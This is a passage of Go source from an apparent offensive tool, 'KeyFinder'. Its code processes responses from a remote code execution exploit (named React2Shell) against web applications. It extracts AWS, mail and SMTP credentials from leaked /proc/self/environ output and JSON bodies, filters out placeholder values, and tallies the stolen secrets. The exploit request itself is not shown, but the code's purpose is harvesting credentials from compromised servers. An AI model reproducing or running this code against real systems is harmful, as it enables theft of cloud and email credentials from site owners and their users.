	if len(strings.TrimSpace(s)) < 5 {
		return ""
	}
	return s
}

// extractAndRouteRCESecrets extracts all secrets from RCE response body,
// routes them through the standard pipeline, and updates the result counter
func (kf *KeyFinder) extractAndRouteRCESecrets(body, baseURL, sourceURL, path string, result *React2ShellRCEResult) {
	// 1) Standard credential extraction via regex patterns
	results := kf.extractScrapingResults(body, baseURL, sourceURL, path)
	for _, r := range results {
		if r.HasCredentials() && !kf.excludedAkias[r.AKIA] {
			r.Path = path
			kf.addResult(r)
			result.SecretsFound++
		}
	}

	// 2) Parse /proc/self/environ format (null-byte separated KEY=VALUE)
	if strings.Contains(body, "AWS_") || strings.Contains(body, "MAIL_") || strings.Contains(body, "SMTP_") {
		envContent := strings.ReplaceAll(body, "\x00", "\n")
		envResults := kf.extractScrapingResults(envContent, baseURL, sourceURL, path+":environ")
		for _, r := range envResults {
			if r.HasCredentials() && !kf.excludedAkias[r.AKIA] {
				r.Path = path + ":environ"
				kf.addResult(r)
				result.SecretsFound++
			}
		}
	}

	// 3) Try to parse JSON responses (Next.js __NEXT_DATA__, metadata API, etc.)
	if strings.Contains(body, "{") {
		var jsonData map[string]interface{}
		if err := json.Unmarshal([]byte(body), &jsonData); err == nil {
			flat := flattenJSON("", jsonData)
			envBlock := strings.Join(flat, "\n")
			jsonResults := kf.extractScrapingResults(envBlock, baseURL, sourceURL, path+":json")
			for _, r := range jsonResults {
				if r.HasCredentials() && !kf.excludedAkias[r.AKIA] {
					r.Path = path + ":json"
					kf.addResult(r)
					result.SecretsFound++
				}
			}
		}
	}
}

// flattenJSON recursively flattens a JSON map into KEY=VALUE lines for credential extraction
func flattenJSON(prefix string, data map[string]interface{}) []string {
	var lines []string
	for k, v := range data {
		fullKey := k
		if prefix != "" {
			fullKey = prefix + "_" + k
		}
		switch val := v.(type) {
		case string:
			lines = append(lines, fullKey+"="+val)
		case map[string]interface{}:
			lines = append(lines, flattenJSON(fullKey, val)...)
		case []interface{}:
			for i, item := range val {
				if m, ok := item.(map[string]interface{}); ok {
					lines = append(lines, flattenJSON(fmt.Sprintf("%s_%d", fullKey, i), m)...)
				} else {
					lines = append(lines, fmt.Sprintf("%s_%d=%v", fullKey, i, item))
				}
			}
		default:
			if val != nil {
				lines = append(lines, fmt.Sprintf("%s=%v", fullKey, val))
			}
		}
	}
	return lines
}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}

func isJunkValue(s string) bool {
	if s == "" || len(s) < 4 {
		return true
	}
	lower := strings.ToLower(s)
	junkPrefixes := []string{
		"your_", "your-", "xxx", "yyy", "test", "example",
		"null", "none", "false", "true", "undefined", "changeme",
		"placeholder", "insert_", "enter_", "replace_", "sample_",
		"{", "<", "$",
	}
	for _, p := range junkPrefixes {
		if strings.HasPrefix(lower, p) {
			return true
		}
	}
	// Contains "=" → likely a raw env var line like "MAIL_ENCRYPTION=null"
	if strings.Contains(s, "=") {
		return true
	}
	// Looks like a URL fragment, not a credential
	if strings.HasPrefix(s, "http") {
		return true
	}
	// Pure IP address or hostname only (no alphanumeric key chars)
	if strings.Count(s, ".") >= 3 && !strings.ContainsAny(s, "@/+") {
		// Might be an IP — allow if it looks like it could be a password anyway
		return false
	}
	return false
}
